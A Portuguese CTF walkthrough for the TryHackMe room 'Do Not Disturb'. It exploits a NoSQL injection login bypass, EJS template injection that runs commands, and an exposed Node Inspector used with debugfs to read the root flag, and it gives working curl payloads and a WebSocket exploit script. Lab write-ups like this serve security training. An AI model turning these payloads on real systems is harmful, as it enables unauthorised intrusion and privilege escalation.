# Dia 7 - Do Not Disturb

Guia da sala [Do Not Disturb](https://tryhackme.com/room/hh-donotdisturb-84a45644). A cadeia passa por injeção NoSQL no login, SSTI em EJS, um Node Inspector acessível localmente e leitura do disco pelo grupo `disk`.

## 1. Entrar no painel de funcionários

Inicie apenas a Lab Machine. Na Kali conectada à VPN, identifique os serviços:

```bash
export TARGET=10.x.x.x
nmap -Pn -sV -p 22,80,9229 "$TARGET"
curl -i "http://$TARGET/staff"
```

O serviço Web está na porta 80; `/staff` exige uma sessão e o formulário de login sugere o usuário `attendant`. O parâmetro `password` aceita um objeto de consulta NoSQL em vez de texto simples:

```bash
curl -i -c cookies.txt \
  -d 'username=attendant&password[$ne]=1' \
  "http://$TARGET/login"
curl -b cookies.txt "http://$TARGET/staff"
```

O redirecionamento para `/staff` e o cookie `connect.sid` confirmam o acesso ao painel.

## 2. Explorar a prévia EJS e obter a flag de usuário

O painel renderiza o campo `template` diretamente com EJS. Confirme a avaliação e, depois, a execução de comandos:

```bash
curl -s -b cookies.txt --data-urlencode 'template=<%= 7*7 %>' \
  "http://$TARGET/staff/preview" | grep -A1 'Preview</label>'

curl -s -b cookies.txt \
  --data-urlencode 'template=<%= global.process.mainModule.require("child_process").execSync("id; cat /home/poolside/user.txt").toString() %>' \
  "http://$TARGET/staff/preview" | grep -A3 'Preview</label>'
```

O resultado aparece como `poolside`, seguido da primeira flag. Envie-a na pergunta de usuário.

## 3. Alcançar o processo de telemetria pelo Node Inspector

Ainda pelo mesmo campo EJS, consulte `http://127.0.0.1:9229/json/list`. A porta 9229 está fechada externamente, mas responde a partir da própria máquina. A lista revela o `webSocketDebuggerUrl` de `processor.js`. O protocolo aceita o método `Runtime.evaluate`, que executa JavaScript no contexto de `pipelinesvc`.

Na Kali, crie este script para executar no alvo. Ele usa o `WebSocket` nativo do Node 22 e salva a resposta em um arquivo temporário:

```javascript
const fs = require('fs');
(async () => {
  const targets = await (await fetch('http://127.0.0.1:9229/json/list')).json();
  const ws = new WebSocket(targets[0].webSocketDebuggerUrl);
  ws.onopen = () => ws.send(JSON.stringify({
    id: 1,
    method: 'Runtime.evaluate',
    params: {
      expression: "process.mainModule.require('child_process').execSync('id; debugfs -R \"cat /root/root.txt\" /dev/nvme0n1p1').toString()",
      returnByValue: true
    }
  }));
  ws.onmessage = event => {
    fs.writeFileSync('/tmp/inspector-result.txt', event.data);
    ws.close();
  };
})();
```

Transfira o script à máquina por meio da SSTI, por exemplo codificando-o em Base64 na Kali, decodificando em `/tmp/inspector.js` e executando `node /tmp/inspector.js` pelo `execSync`. Leia `/tmp/inspector-result.txt` pela mesma prévia EJS. A identidade retornada deve incluir `pipelinesvc` e o grupo `disk`; esse grupo permite ao `debugfs` ler o sistema de arquivos bruto em `/dev/nvme0n1p1`. Se o dispositivo da sua instância for diferente, confirme-o com `lsblk -o NAME,PATH,MOUNTPOINT` antes de executar o script. O resultado contém a flag root.

Envie a flag, confirme 100% de progresso e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the user flag? | `THM{w4r...}` |
| 1 | 2 | What is the root flag? | `THM{r4w...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar ao índice Hacker Holidays 2026](README.md)
